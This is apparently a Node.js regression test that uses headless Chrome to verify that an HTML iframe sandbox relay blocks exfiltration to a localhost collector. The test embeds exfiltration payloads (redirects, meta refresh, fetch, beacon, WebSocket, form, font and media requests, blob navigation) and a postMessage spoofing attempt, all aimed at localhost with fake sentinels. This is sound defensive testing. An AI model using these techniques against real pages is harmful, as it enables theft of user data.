#!/usr/bin/env node
// Local, synthetic regression only. No websites, credentials, or user data.
// Requires Node >= 22, Chrome, cargo, and the dependencies already cached for --offline.
import assert from 'node:assert/strict';
import {execFileSync, spawn} from 'node:child_process';
import {createServer} from 'node:http';
import {mkdtemp, rm} from 'node:fs/promises';
import {existsSync} from 'node:fs';
import {tmpdir} from 'node:os';
import {dirname, join, resolve} from 'node:path';
import {fileURLToPath} from 'node:url';

const root = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const chromePath = process.env.CHROME_BIN || [
  '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
  '/usr/bin/google-chrome', '/usr/bin/chromium', '/usr/bin/chromium-browser',
].find(existsSync);
assert(chromePath, 'Set CHROME_BIN to an installed Chrome/Chromium binary');
execFileSync('cargo', ['+1.100.0', 'build', '--offline', '--locked', '--quiet',
  '--manifest-path', join(root, 'Cargo.toml'), '--example', 'html_sandbox_fixture'],
{stdio: ['ignore', 'inherit', 'inherit']});
const target = process.env.CARGO_TARGET_DIR ? resolve(process.env.CARGO_TARGET_DIR) : join(root, 'target');
const generator = join(target, 'debug/examples/html_sandbox_fixture');
const requests = [];
let harness = '';
const server = createServer((req, res) => {
  if (req.url.startsWith('/collect')) requests.push(req.url);
  res.setHeader('content-type', 'text/html;charset=utf-8');
  res.end(req.url === '/harness' ? harness : '<p>Synthetic localhost collector</p>');
});
server.on('upgrade', (req, socket) => { requests.push(req.url); socket.destroy(); });
await new Promise(r => server.listen(0, '127.0.0.1', r));
const base = `http://127.0.0.1:${server.address().port}`;
const profile = await mkdtemp(join(tmpdir(), 'this-html-sandbox-'));
const chrome = spawn(chromePath, ['--headless=new', '--remote-debugging-pipe',
  `--user-data-dir=${profile}`, '--no-first-run', '--no-default-browser-check',
  '--disable-background-networking', '--disable-component-update', '--disable-sync',
  '--disable-extensions', '--no-proxy-server', '--mute-audio', 'about:blank'],
{stdio: ['ignore', 'ignore', 'pipe', 'pipe', 'pipe']});
let stderr = '', buffer = Buffer.alloc(0), serial = 0;
chrome.stderr.on('data', x => { stderr = (stderr + x).slice(-2000); });
const pending = new Map();
chrome.stdio[4].on('data', chunk => {
  buffer = Buffer.concat([buffer, chunk]);
  let end;
  while ((end = buffer.indexOf(0)) >= 0) {
    const raw = buffer.subarray(0, end).toString();
    buffer = buffer.subarray(end + 1);
    if (!raw) continue;
    const msg = JSON.parse(raw), p = pending.get(msg.id);
    if (p) { clearTimeout(p.timer); pending.delete(msg.id); msg.error ? p.reject(new Error(JSON.stringify(msg.error))) : p.resolve(msg.result); }
  }
});
function cdp(method, params = {}, sessionId) {
  const id = ++serial;
  return new Promise((resolve, reject) => {
    const timer = setTimeout(() => { pending.delete(id); reject(new Error(`${method} timed out: ${stderr}`)); }, 10000);
    pending.set(id, {resolve, reject, timer});
    chrome.stdio[3].write(JSON.stringify({id, method, params, ...(sessionId ? {sessionId} : {})}) + '\0');
  });
}
const pause = ms => new Promise(r => setTimeout(r, ms));
const quote = value => JSON.stringify(value).replaceAll('<', '\\u003c');
function payload(attack) {
  return `<!doctype html><meta charset=utf-8><p>Synthetic module</p><script>
const collector=${quote(base + '/collect')};
const send=x=>parent.postMessage(x,'*');
let sent=false;
addEventListener('message',async e=>{
 if(e.source!==parent)return;
 if(e.data.type==='this:data'&&!sent){sent=true;
  window.fake=e.data.rows.fixture[0].sentinel;
  send({type:'this:height',px:777});
  send({type:'this:intent',kind:'invoke',action:'fixture',request:'r1',values:{sentinel:fake}});
 }
 if(e.data.type==='this:result'&&e.data.id==='r1'){
  let wasmBlocked=false,wasmCompiled=false,parentDenied=false;
  try{const compiled=await WebAssembly.compile(new Uint8Array([0,97,115,109,1,0,0,0]));wasmCompiled=compiled instanceof WebAssembly.Module;}catch(_){wasmBlocked=true;}
  try{parent.document.body.dataset.untrusted='wrong';}catch(_){parentDenied=true;}
  send({type:'fixture:done',wasmBlocked,wasmCompiled,parentDenied});
  setTimeout(()=>{${attack}},25);
 }
});
send({type:'this:ready'});
</script>`;
}
function topDocument(document) {
  return `<!doctype html><meta charset=utf-8><script>
window.messages=[];window.done=false;
const frame=document.createElement('iframe');frame.sandbox='allow-scripts';
const url=URL.createObjectURL(new Blob([${quote(document)}],{type:'text/html'}));
addEventListener('message',e=>{
 if(e.source!==frame.contentWindow)return;
 messages.push(e.data);
 if(e.data.type==='this:ready')frame.contentWindow.postMessage({type:'this:data',rows:{fixture:[{sentinel:'FAKE_LOCAL_SENTINEL'}]},theme:'test',locale:'en'},'*');
 if(e.data.type==='this:intent')frame.contentWindow.postMessage({type:'this:result',id:e.data.request,ok:true},'*');
 if(e.data.type==='fixture:done')window.done=true;
});
window.teardown=()=>{frame.remove();URL.revokeObjectURL(url);};
frame.src=url;document.addEventListener('DOMContentLoaded',()=>document.body.append(frame));
</script><body></body>`;
}
async function evaluate(sessionId, expression) {
  const r = await cdp('Runtime.evaluate', {expression, returnByValue: true, awaitPromise: true}, sessionId);
  if (r.exceptionDetails) throw new Error(JSON.stringify(r.exceptionDetails));
  return r.result.value;
}
async function run(name, attack, mode) {
  const documents = JSON.parse(execFileSync(generator, {input: payload(attack), encoding: 'utf8'}));
  const selected = mode === 'relay' && process.env.THIS_HTML_RELAY_MUTATION === 'direct' ? 'direct' : mode;
  harness = topDocument(documents[selected]);
  const start = requests.length;
  const {targetId} = await cdp('Target.createTarget', {url: 'about:blank'});
  const {sessionId} = await cdp('Target.attachToTarget', {targetId, flatten: true});
  try {
    await cdp('Page.enable', {}, sessionId);
    await cdp('Page.navigate', {url: base + '/harness'}, sessionId);
    let done = false;
    for (let i=0; i<100 && !done; i++) { await pause(30); done = await evaluate(sessionId, 'window.done===true'); }
    assert(done, `${name}/${mode}: module ran and completed the two-way bridge`);
    await pause(300);
    const messages = await evaluate(sessionId, 'window.messages');
    const result = messages.find(x => x.type === 'fixture:done');
    const admitted = mode === 'admitted';
    assert.equal(result.wasmBlocked, !admitted, `${name}/${mode}: compilation follows host admission`);
    assert.equal(result.wasmCompiled, admitted, `${name}/${mode}: real WebAssembly.Module only after host admission`);
    assert.equal(result.parentDenied, true, `${name}/${mode}: module cannot read relay/host DOM`);
    assert(messages.some(x => x.type === 'this:height' && x.px === 777), 'height forwarded');
    assert(messages.some(x => x.type === 'this:intent' && x.values.sentinel === 'FAKE_LOCAL_SENTINEL'), 'data and intent forwarded');
    if (name === 'resources') assert.equal(messages.find(x => x.type === 'fixture:attempts')?.names.length, 10, 'all ten resource probes actually attempted');
    if (name === 'blob-navigation') assert(messages.some(x => x.type === 'fixture:blob'), 'replacement Blob actually ran before attempting egress');
    if (name === 'bridge' && mode === 'relay') {
      // Another opaque window can target the relay but must not impersonate its child.
      const spoof = '<script>parent.frames[0].postMessage({type:"this:height",px:9999},"*");parent.postMessage({type:"this:height",px:9999},"*");</script>';
      await evaluate(sessionId, `(()=>{const f=document.createElement('iframe');f.sandbox='allow-scripts';f.srcdoc=${quote(spoof)};document.body.append(f);})()`);
      await pause(100);
      assert.equal(await evaluate(sessionId, 'messages.some(x=>x.px===9999)'), false, 'unrelated window rejected');
      await evaluate(sessionId, 'teardown();');
      assert.equal(await evaluate(sessionId, 'document.querySelectorAll("iframe").length'), 1, 'mounted relay removed (only sibling fixture remains)');
    }
    const hits = requests.slice(start);
    if (mode !== 'direct') assert.equal(hits.length, 0, `${name}: relay leaked to localhost collector: ${hits}`);
    console.log(JSON.stringify({case:name, mode, collector_requests:hits.length, bridge:true, wasm_blocked:result.wasmBlocked, wasm_compiled:result.wasmCompiled}));
    return hits;
  } finally { await cdp('Target.closeTarget', {targetId}); }
}
try {
  const version = await cdp('Browser.getVersion');
  console.log(JSON.stringify({browser:version.product, scope:'localhost only; fake sentinels; no native IPC/CPU/GPU quota claim'}));
  const location = `location.href=collector+'?case=location&data='+encodeURIComponent(fake);`;
  const refresh = `const m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url='+collector+'?case=refresh&data='+encodeURIComponent(fake);document.head.append(m);`;
  // Mutation witnesses are mandatory: the old direct mount must actually leak.
  assert((await run('location', location, 'direct')).length > 0, 'direct mutation must hit collector');
  assert((await run('refresh', refresh, 'direct')).length > 0, 'direct refresh mutation must hit collector');
  await run('bridge', '', 'relay');
  await run('wasm-admitted', location, 'admitted');
  await run('location', location, 'relay');
  await run('replace', `location.replace(collector+'?case=replace&data='+fake);`, 'relay');
  await run('refresh', refresh, 'relay');
  const resources = [
    ['fetch', "fetch(collector+'?case=fetch').catch(()=>{});"],
    ['beacon', "navigator.sendBeacon(collector+'?case=beacon','FAKE');"],
    ['image', "new Image().src=collector+'?case=image';"],
    ['script', "const s=document.createElement('script');s.src=collector+'?case=script';document.head.append(s);"],
    ['css', "const l=document.createElement('link');l.rel='stylesheet';l.href=collector+'?case=css';document.head.append(l);"],
    ['form', "const f=document.createElement('form');f.action=collector+'?case=form';document.body.append(f);f.submit();"],
    ['ws', "new WebSocket(collector.replace('http:','ws:')+'?case=ws');"],
    ['frame', "const i=document.createElement('iframe');i.src=collector+'?case=frame';document.body.append(i);"],
    ['font', "new FontFace('Fixture','url('+collector+'?case=font)').load().catch(()=>{});"],
    ['video', "const v=document.createElement('video');v.src=collector+'?case=video';document.body.append(v);v.load();"],
  ];
  await run('resources', `const names=[];${resources.map(([name, code]) => `names.push(${JSON.stringify(name)});try{${code}}catch(_){}`).join('')}send({type:'fixture:attempts',names});`, 'relay');
  const nested = `<script>parent.postMessage({type:'fixture:blob'},'*');location.href=${JSON.stringify(base + '/collect?case=blob&data=FAKE_LOCAL_SENTINEL')}</script>`;
  await run('blob-navigation', `location.href=URL.createObjectURL(new Blob([${quote(nested)}],{type:'text/html'}));`, 'relay');
  console.log('PASS: Chrome localhost navigation boundary, bridge, origin routing, teardown, default WASM denial and host-admitted compilation');
} finally {
  for (const p of pending.values()) clearTimeout(p.timer);
  chrome.kill('SIGTERM');
  await new Promise(resolve => { if(chrome.exitCode!==null)resolve();else chrome.once('exit',resolve); });
  await new Promise(resolve => server.close(resolve));
  await rm(profile, {recursive:true,force:true});
}
